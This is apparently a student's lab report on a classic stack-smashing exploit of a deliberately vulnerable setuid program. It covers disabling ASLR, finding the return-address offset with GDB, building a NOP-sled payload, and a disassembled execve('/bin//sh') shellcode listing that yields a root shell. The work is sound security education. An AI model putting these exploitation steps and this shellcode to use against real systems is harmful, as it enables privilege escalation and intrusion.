# Lab 5 Report

This week's objective is to understand in detail the buffer overflow attack known as "smashing the stack".

## Question 1: Tasks 1-3 Implementation

### Task 1: Understanding and Testing Shellcode

**Objective:** understand **shellcode** — machine code that spawns a shell `/bin/sh` when injected via buffer overflow.

The main goal of Task 1 is to verify that the provided shellcode correctly spawns a shell when executed from the stack. This confirms the shellcode works before using it in a buffer overflow exploit.

Before diving into the task, we need to disable certain countermeasures, including address space randomizer via:

```sh
$ sudo sysctl -w kernel.randomize_va_space=0
```

and configuring /bin/sh to link to zsh:

```sh
$ sudo ln -sf /bin/zsh /bin/sh
```

Procedure:

1. Run make to compile call_shellcode.c into two binaries, a32.out and a64.out, compiled with -m32 -z execstack and -z execstack flags respectively.

```
make
```

2. Execute both binaries with (separately):

```sh
./a32.out
./a64.out
```

3. We can observe that a new shell was launched in both cases

![runnin the shells](./docs/images/logbook5/task1_output.png)

**Conclusion:** The supplied shellcode successfully spawns an interactive shell on both 32-bit and 64-bit builds.

**Note:** If we execute the a64.out shell with normal permissions (without setUID) or sh pointing to dash, the shell executes with normal user. If we make the a64.out a setUID program and point sh to zsh, we can see that the shell runs with root permissions.

![running shell with setuid](./docs/images/logbook5/shell_setuid.png)

### Task 2: Buffer Overflow Setup

**Objective:** Configure and understand the buffer-overflow vulnerability in `stack.c` and how input from `badfile` overflows the stack buffer in `bof()`.

1. Navigate to the lab's code directory containing the Makefile.

2. Modify the Makefile to set the buffer size L1 according to the formula 100 + 8\*G, where G is our group number (3).

```Makefile
FLAGS    = -z execstack -fno-stack-protector
FLAGS_32 = -m32
TARGET   = stack-L1 stack-L2 stack-L3 stack-L4 stack-L1-dbg stack-L2-dbg stack-L3-dbg stack-L4-dbg

L1 = 124  # L1 = 100 + 8 * 3
```

3. Compile the stack.c code using the Makefile configuration.

4. Two binaries were created: stack-L1 and stack-L1-dbg (used for debugging purposes).

![Make stack L1](./docs/images/logbook5/make_stackL1.png)

### Task 3: Exploiting the Buffer Overflow

**Objective:** Exploit the buffer overflow vulnerability in `stack-L1` to spawn a shell by overwriting the return address with the address of injected shellcode.

When `strcpy()` copies this content into the buffer, it will overflow, overwrite the **saved** `%ebp`, and replace the original return address with our chosen address, which will point back into our NOP sled.

### Step 1: Finding the Offset to the Return Address

First, we need to determine the exact number of bytes between the start of our buffer and the location of the return address on the stack. We use GDB for this.

1.  Load the debug-enabled binary into GDB:

    ```sh
    $ gdb stack-L1-dbg
    ```

2.  Set a breakpoint at the beginning of the vulnerable function `bof`, run the program and jump to the buffer declaration.

    ```c
    gdb-peda$ break bof
    gdb-peda$ run
    gdb-peda$ next
    ```

3.  Once the breakpoint is hit, we find the memory addresses of the frame pointer (`%ebp`) and the start of `buffer`.

    ```c
    gdb-peda$ p $ebp
    $1 = (void *) 0xffffcb58
    gdb-peda$ p &buffer
    $2 = (char (*)[124]) 0xffffcad4
    ```

4.  Calculate the distance between them in bytes.
    ```c
    gdb-peda$ p/d $1 - (void*)$2
    $3 = 132
    ```

The output shows there are 132 bytes between the start of `buffer` and the saved `%ebp`. In the 32-bit calling convention, the return address is stored immediately after the saved `%ebp` (at `%ebp + 4`).

Therefore, the offset from the start of the buffer to the return address is **132 + 4 = 136 bytes**.

### Step 2: Crafting the Exploit Payload

Now we can construct the payload. Our goal is to overwrite the return address with an address that points to the beginning of our buffer, where we will place the shellcode.

Due to differences in stack addresses when running a program inside GDB versus directly in the shell, guessing the exact address of the buffer is difficult. To overcome this, we use a **NOP sled**: a long sequence of `NOP` (No-Operation, opcode `0x90`) instructions placed before the shellcode. If the return address points anywhere within this sled, the CPU will execute the `NOP`s until it reaches and executes our shellcode.

To analyze the buffer overflow behavior in stack-L1, we first create a test input file:

```sh
python3 -c 'print("A"*517)' > badfile  # Create file with 517 'A' characters
```

Next, we examine the buffer contents in GDB before and after the overflow:

```c
gdb-peda$ break bof    # Set breakpoint at vulnerable function
gdb-peda$ run         # Run until breakpoint
gdb-peda$ next       # Execute next instruction
```

First, we examine the initial 20 bytes of the buffer to observe its original state:

```c
gdb-peda$ x/20c &buffer   # Examine buffer contents in bytes
0xffffcad4:	0x0	0x0	0x0	0x0	0x22	0x70	0x55	0x56
0xffffcadc:	0x10	0x0	0x0	0x0	0x31	0x70	0x55	0x56
0xffffcae4:	0x74	0xcf	0xff	0xff
```

To get a better view of the memory layout, we examine the first 20 32-bit words:

```c
gdb-peda$ x/20xw &buffer
0xffffcad4:	0x00000000	0x56557022	0x00000010	0x56557031
0xffffcae4:	0xffffcf74	0xf7ffd590	0xf7fc93e0	0x00000000
0xffffcaf4:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffcb04:	0x00000000	0xf7e18d70	0xf7fb1d20	0x00000000
0xffffcb14:	0xf7dd600c	0xf7ddc311	0xf7ffd590	0xffffcb30
```

Execute strcpy()

```c
gdb-peda$ next
```

After executing strcpy(), we observe the buffer's contents have been modified:

```c
gdb-peda$ x/20xw &buffer    # Examine buffer in 32-bit word format
0xffffcad4:	0x41414141	0x41414141	0x41414141	0x41414141
0xffffcae4:	0x41414141	0x41414141	0x41414141	0x41414141
0xffffcaf4:	0x41414141	0x41414141	0x41414141	0x41414141
0xffffcb04:	0x41414141	0x41414141	0x41414141	0x41414141
0xffffcb14:	0x41414141	0x41414141	0x41414141	0x41414141
```

The output reveals that 517 bytes starting from `&buffer[0]` have been overwritten with the value 0x41 (ASCII code for 'A'). This confirms our successful buffer overflow.

```c
gdb-peda$ x/520c &buffer

[...]
0xffffccc4:	0x41	0x41	0x41	0x41	0x41	0x41	0x41	0x41
0xffffcccc:	0x41	0x41	0x41	0x41	0x41	0x41	0x41	0x41
0xffffccd4:	0x41	0x41	0x41	0x41	0x41	0x5	0x2	0x0

```

Knowing that the return address is located at `$ebp + 4` (which is at `(&buffer[0] + 132) + 4`), we can confirm that the return address was also overwritten by the content of badfile.

### Exploitation Strategy

Our initial objective was to set the return address to point directly to the shellcode within the buffer. However, this proved challenging due to the precise address requirements and environmental differences between GDB and normal execution.

#### Refined Approach

We developed a more reliable strategy using the NOP sled technique:

1. Instead of targeting the exact shellcode location, we aim to point the return address to the NOP sled region.
2. We calculate this address by adding an offset to the `%ebp` value obtained from GDB.

#### Technical Rationale

This approach works because:

1. The actual runtime `%ebp` value is typically higher than the GDB-reported value due to GDB's stack modifications
2. The memory layout follows a predictable pattern: return address (`ra`), followed by NOP sled, followed by shellcode
3. Even if the true `%ebp` value differs from GDB's value, by replacing the original `ra` by `GDB's %ebp + <step>`, where step would be a greater step than the one needed if we started at the runtime's `%ebp`, we can then fall within the NOP sled region, ensuring successful exploitation

Now let's set exploit.py variables to generate the `badfile`.

#### Implementation and Results

**Initial Attempt:**
Our first attempt used a conservative step from `ra` but failed to achieve code execution.
![First exploitation attempt failed](./docs/images/logbook5/exploit_failed.jpg)

**Successful Exploitation:**
After adjusting our calculations and increasing the step, our second attempt succeeded.
![Successful exploitation](./docs/images/logbook5/exploit_solved.jpg)

**Achievement:** The exploit successfully spawned a root shell, leveraging the set-uid permission of `stack-L1`. This demonstrates the critical security implications of buffer overflow vulnerabilities in privileged programs.

## Question 2: Memory Layout Analysis

In this section, we analyze the memory layout of our successful buffer overflow exploit to understand precisely how the shellcode injection and execution worked. We'll examine three key components: the buffer location, the return address, and the shellcode position.

### Setup and Environment Preparation

To ensure consistent and accurate memory analysis, we first eliminated variables that could affect stack addresses in GDB:

```sh
[10/24/25]seed@VM:~/.../code$ gdb /home/seed/labs/Lab5/code/stack-L1-dbg
```

```c
# Configure GDB environment for accurate analysis
gdb-peda$ set env _=/home/seed/labs/Lab5/code/stack-L1-dbg
gdb-peda$ unset env LINES
gdb-peda$ unset env COLUMNS
```

### Memory Structure Analysis

Our exploit's memory layout consists of three critical regions:

#### 1. Buffer Region (`0xffffcae4` - `0xffffcce9`)

```c
gdb-peda$ p &buffer
$3 = (char (*)[124]) 0xffffcae4
```

- Starting address: `0xffffcae4`
- Total size: 517 bytes (our crafted payload)
- Content structure (in ascending memory addresses): [NOPs][return address][NOPs][shellcode][NOPs]

#### 2. Return Address Location (`0xffffcb6c`)

```c
gdb-peda$ p $ebp
$1 = (void *) 0xffffcb68
```

- Located at: `$ebp + 4 = 0xffffcb6c`
- Original value: Overwritten with `0xffffcc20`
- Verification of overwrite:

```c
gdb-peda$ x/wx $ebp+4
0xffffcb6c:	0xffffcc20
```

#### 3. Shellcode Position (`0xffffcc74`)

- Starts at: `0xffffcae4 + 400`
- Surrounded by NOP sleds for reliable execution


To help visualize this:

<img src="./docs/images/logbook5/layout.png" alt="layout" width="300"/>

### Memory Layout Verification

Using GDB's examine command, we can see the complete memory layout from 4 bytes before our buffer:

```c
gdb-peda$ x/600i (char*)&buffer - 4
   0xffffcae0:	add    BYTE PTR [eax],al    # Buffer start - 4
   0xffffcae2:	add    BYTE PTR [eax],al
   0xffffcae4:	nop                         # Buffer start + NOP sled
   [ More NOPS... ]
   0xffffcb6b:	nop
   0xffffcb6c:	and    ah,cl                # Overwritten return address
   0xffffcb6e:	(bad)
   0xffffcb6f:	call   DWORD PTR [eax-0x6f6f6f70]
   0xffffcb75:	nop
   [ More NOPS... ]
   0xffffcc73:	nop
   0xffffcc74:	xor    eax,eax              # Start of shellcode
   0xffffcc76:	push   eax                  # Push NULL
   0xffffcc77:	push   0x68732f2f          # Push "//sh"
   0xffffcc7c:	push   0x6e69622f          # Push "/bin"
   0xffffcc81:	mov    ebx,esp             # First arg: "/bin//sh"
   0xffffcc83:	push   eax                 # Push NULL
   0xffffcc84:	push   ebx                 # Push pointer to "/bin//sh"
   0xffffcc85:	mov    ecx,esp            # Second arg: array pointer
   0xffffcc87:	xor    edx,edx            # Third arg: NULL
   0xffffcc89:	xor    eax,eax            # Clear eax
   0xffffcc8b:	mov    al,0xb             # syscall: execve()
   0xffffcc8d:	int    0x80               # Execute syscall
   0xffffcc8f:	nop                       # End of shellcode
   [ More NOPS... ]
   0xffffcce8:	nop
   0xffffcce9:	add    eax,0x2            # End of our buffer
   0xffffccee:	add    BYTE PTR [eax],al
   [ More add BYTE PTR [eax],al ...]
```

### Memory Layout Summary

Our analysis reveals a carefully structured memory layout:

1. The buffer begins with a large NOP sled (`0x90` bytes)
2. The return address is overwritten to point into this NOP sled
3. The shellcode is positioned after the return address location
4. The NOP sled ensures reliable execution even with small address variations

This layout demonstrates why our exploit works:

- When the function returns, it jumps to `0xffffcc20` (in our NOP sled)
- The CPU executes NOPs until reaching our shellcode
- The shellcode executes `/bin/sh` through the `execve` system call
- The process continues with elevated privileges due to the setuid bit